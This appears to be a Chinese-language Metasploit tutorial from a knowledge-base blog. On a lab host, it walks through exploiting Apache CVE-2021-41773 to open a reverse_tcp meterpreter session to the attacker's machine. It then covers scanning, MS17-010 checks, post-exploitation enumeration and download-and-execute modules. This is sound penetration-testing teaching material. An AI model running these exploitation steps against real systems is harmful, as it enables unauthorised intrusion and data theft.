---
title: "Metasploit：按模块组织的漏洞利用"
date: 2025-08-07
categories: [知识仓库,工具使用]
tags: [Metasploit,msfconsole,漏洞利用,模块,payload]
---

Metasploit 把渗透里要用到的东西拆成模块：漏洞利用是 exploit，利用成功后在目标上执行的是 payload，扫漏洞和扫服务的是 auxiliary，拿到权限后做的事是 post。用的时候就是先搜到模块，设好参数，再运行。

Kali 自带，直接 `msfconsole` 进入。第一次启动会连自带的 PostgreSQL，稍慢，看到提示符 `msf6 >` 就可以输入命令。下面的目标用实验机 `192.168.1.10`。

### **<span style="color:#3498db">总结</span>**

一次利用固定是这几步，不管打的是什么漏洞：

| 步骤 | 命令 | 作用 |
| --- | --- | --- |
| 搜模块 | `search` | 按 CVE 号、服务名或类型找模块 |
| 选模块 | `use` | 进入模块，提示符会变成模块路径 |
| 看参数 | `show options` | 列出必填项和可选项 |
| 填参数 | `set` | 设目标地址、端口、payload |
| 确认能打 | `check` | 只检测不利用，不是每个模块都有 |
| 执行 | `run` 或 `exploit` | 发送利用 |

模块分四类，路径前缀就是分类：

| 类型 | 路径前缀 | 做什么 |
| --- | --- | --- |
| exploit | `exploit/` | 利用漏洞拿到执行权限 |
| payload | `payload/` | 利用成功后执行的代码，单独也能生成 |
| auxiliary | `auxiliary/` | 扫描、口令尝试、协议探测，不拿 shell |
| post | `post/` | 已有会话之后的信息收集和提权 |

### **<span style="color:#3498db">参数速查</span>**

**msfconsole 里常用的命令**

| 命令 | 说明 |
| --- | --- |
| `search <关键字>` | 搜索模块，关键字可以是 CVE 号、服务名、平台 |
| `search type:auxiliary <关键字>` | 限定模块类型再搜 |
| `use <编号或路径>` | 使用搜索结果的编号，或直接给模块完整路径 |
| `info` | 看当前模块的说明、适用版本、参考链接 |
| `show options` | 看当前模块的参数 |
| `show payloads` | 列出这个 exploit 能搭配的 payload |
| `set <参数> <值>` | 设置参数，只对当前模块有效 |
| `setg <参数> <值>` | 全局设置，新建的模块都会继承 |
| `check` | 检测目标是否存在该漏洞，不发送利用 |
| `run` / `exploit` | 执行模块 |
| `sessions` | 列出已经拿到的会话 |
| `sessions -i <编号>` | 进入某个会话 |

**exploit 模块几乎都有的参数**

| 参数 | 说明 |
| --- | --- |
| `RHOSTS` | 目标地址，单个 IP 或网段 |
| `RPORT` | 目标端口 |
| `LHOST` | 自己的地址，payload 回连用 |
| `LPORT` | 自己监听的端口，回连用 |
| `PAYLOAD` | 指定利用成功后执行的 payload |

### **<span style="color:#3498db">一、搜索和选择模块</span>**

```bash
msf6 > search cve-2021-41773
```
{: .nolineno }

```text
Matching Modules
================

   #  Name                                     Disclosure Date  Rank     Check  Description
   -  ----                                     ---------------  ----     -----  -----------
   0  exploit/multi/http/apache_normalize_path 2021-10-05       excellent Yes   Apache 2.4.49/2.4.50 Traversal RCE
```
{: .nolineno }

输出里有三列值得看。Rank 是模块可靠程度，`excellent` 最高，往下是 `great`、`good`、`normal`、`average`、`low`，选的时候优先高的。Check 为 `Yes` 表示这个模块实现了 `check` 命令，可以先验证再打。Description 是漏洞简述。

```bash
msf6 > use 0
msf6 exploit(multi/http/apache_normalize_path) > info
```
{: .nolineno }

`use` 后面跟编号或完整路径都行。`info` 会给出受影响的版本范围和参考链接，用来核对目标到底在不在影响范围内，比 Description 那一行详细。

搜的时候可以加条件缩小范围：

```bash
msf6 > search type:auxiliary name:smb
msf6 > search platform:linux cve-2021 rank:excellent
```
{: .nolineno }

### **<span style="color:#3498db">二、设置参数</span>**

```bash
msf6 exploit(multi/http/apache_normalize_path) > show options

Module options (exploit/multi/http/apache_normalize_path):

   Name     Current Setting  Required  Description
   ----     ---------------  --------  -----------
   RHOSTS                    yes       The target host(s)
   RPORT    80               yes       The target port
   SSL      false            no        Negotiate SSL/TLS
   TARGETURI /               yes       Base path

Payload options (linux/x64/meterpreter/reverse_tcp):

   Name   Current Setting  Required  Description
   ----   ---------------  --------  -----------
   LHOST                   yes       The listen address
   LPORT  4444             yes       The listen port
```
{: .nolineno }

Required 为 `yes` 且 Current Setting 为空的必须填，否则跑不起来：

```bash
msf6 exploit(multi/http/apache_normalize_path) > set RHOSTS 192.168.1.10
msf6 exploit(multi/http/apache_normalize_path) > set LHOST 192.168.1.20
msf6 exploit(multi/http/apache_normalize_path) > set LPORT 4444
```
{: .nolineno }

连续打同一个网段时，`LHOST` 每次都要填，可以用 `setg LHOST 192.168.1.20` 设成全局，后面开新模块就不用再设了。`RHOSTS` 不建议全局设置，换目标时容易忘了改，打到不该打的机器上。

### **<span style="color:#3498db">三、payload 的选择</span>**

payload 是利用成功后在目标上跑的那段代码。`show payloads` 列出当前 exploit 能用的，名字分成四段：

```text
linux/x64/meterpreter/reverse_tcp
平台 / 架构 / 类型 / 连接方向
```
{: .nolineno }

| 片段 | 常见取值 | 含义 |
| --- | --- | --- |
| 平台 | `linux`、`windows`、`php`、`cmd` | 目标是什么系统 |
| 架构 | `x86`、`x64` | 目标进程的位数 |
| 类型 | `meterpreter`、`shell` | meterpreter 功能多，shell 只给一个命令行 |
| 方向 | `reverse_tcp`、`bind_tcp` | reverse 是目标回连过来，bind 是自己去连目标 |

默认选 `reverse_tcp`。目标在内网、出站没有限制时，回连最省事。目标出站被防火墙拦住、但入站端口可达时才用 `bind_tcp`。

`php`、`java` 这类平台的 payload 不依赖系统架构，打 Web 漏洞时优先用，省得猜目标是 32 位还是 64 位。

### **<span style="color:#3498db">四、检测和执行</span>**

模块支持 `check` 的话先跑一遍：

```bash
msf6 exploit(multi/http/apache_normalize_path) > check

[*] 192.168.1.10:80 - The target appears to be vulnerable.
```
{: .nolineno }

`appears to be vulnerable` 只说明版本和特征对得上，不保证一定能利用成功。返回 `not vulnerable` 就没必要继续了。

```bash
msf6 exploit(multi/http/apache_normalize_path) > run

[*] Started reverse TCP handler on 192.168.1.20:4444
[*] Sending payload
[*] Meterpreter session 1 opened (192.168.1.20:4444 -> 192.168.1.10:51234)

meterpreter >
```
{: .nolineno }

看到 `session opened` 就是拿到会话了。提示符变成 `meterpreter >` 表示已经在目标上，`shell` 可以切到系统自带的命令行，`background` 把会话放到后台回到 msfconsole。

```bash
meterpreter > background
msf6 exploit(multi/http/apache_normalize_path) > sessions

  Id  Name  Type                   Information        Connection
  --  ----  ----                   -----------        ----------
  1         meterpreter x64/linux  www-data @ web01   192.168.1.20:4444 -> 192.168.1.10:51234
```
{: .nolineno }

`sessions -i 1` 重新进入。会话信息里能看到当前用户，这里是 `www-data`，说明拿到的是 Web 服务的权限，不是 root。

### **<span style="color:#3498db">五、auxiliary 扫描模块</span>**

不是所有模块都是为了拿 shell。auxiliary 用来做探测和验证，用法一样，只是没有 payload。

端口扫描：

```bash
msf6 > use auxiliary/scanner/portscan/tcp
msf6 auxiliary(scanner/portscan/tcp) > set RHOSTS 192.168.1.0/24
msf6 auxiliary(scanner/portscan/tcp) > set PORTS 22,80,443,3306,8080
msf6 auxiliary(scanner/portscan/tcp) > run
```
{: .nolineno }

```text
[+] 192.168.1.10:          - 192.168.1.10:22 - TCP OPEN
[+] 192.168.1.10:          - 192.168.1.10:80 - TCP OPEN
[+] 192.168.1.15:          - 192.168.1.15:3306 - TCP OPEN
[*] Scanned 256 of 256 hosts (100% complete)
```
{: .nolineno }

这类扫描 msfconsole 做得不如 nmap 快，好处是结果直接进了 Metasploit 的数据库，后面选目标不用再抄一遍。

服务版本和已知漏洞的扫法：

```bash
msf6 > use auxiliary/scanner/http/http_version
msf6 > use auxiliary/scanner/smb/smb_ms17_010
```
{: .nolineno }

`smb_ms17_010` 这类模块只判断目标有没有该漏洞，对应的 exploit 模块才负责利用。先扫再打，比直接对整个网段落 exploit 稳妥。

### **<span style="color:#3498db">六、拿到会话之后</span>**

post 模块要求已经有会话，通过 `SESSION` 参数指定：

```bash
msf6 > use post/linux/gather/enum_system
msf6 post(linux/gather/enum_system) > set SESSION 1
msf6 post(linux/gather/enum_system) > run
```
{: .nolineno }

```text
[*] 192.168.1.10 - Linux web01 5.10.0-21-amd64 #1 SMP Debian 5.10.162-1 x86_64
[*] 192.168.1.10 - Hostname: web01
[*] 192.168.1.10 - User: www-data
[*] 192.168.1.10 - Interfaces:
eth0  192.168.1.10/24
```
{: .nolineno }

常用的 post 模块：

| 模块 | 作用 |
| --- | --- |
| `post/linux/gather/enum_system` | 收集系统版本、用户、网卡 |
| `post/linux/gather/enum_configs` | 收集配置文件 |
| `post/multi/recon/local_exploit_suggester` | 根据当前会话的系统信息，列出可能用得上的本地提权模块 |
| `post/linux/manage/download_exec` | 下载文件并执行 |

`local_exploit_suggester` 的输出只是候选，它根据版本号匹配，不代表每个都能成功，挑 Rank 高的逐个试。

### **<span style="color:#3498db">注意</span>**

- `run` 之前再看一眼 `RHOSTS`。`setg` 过的参数会一直留着，换目标时最容易打错机器。
- exploit 失败时先看回显。`Exploit completed, but no session was created` 多半是 payload 被拦截或者回连端口没通，换 `LPORT` 或换 payload 类型再试，不是模块本身坏了。
- meterpreter 会话依赖网络连接，目标重启或网络中断会话就没了。需要留存的信息在会话断开前取走。
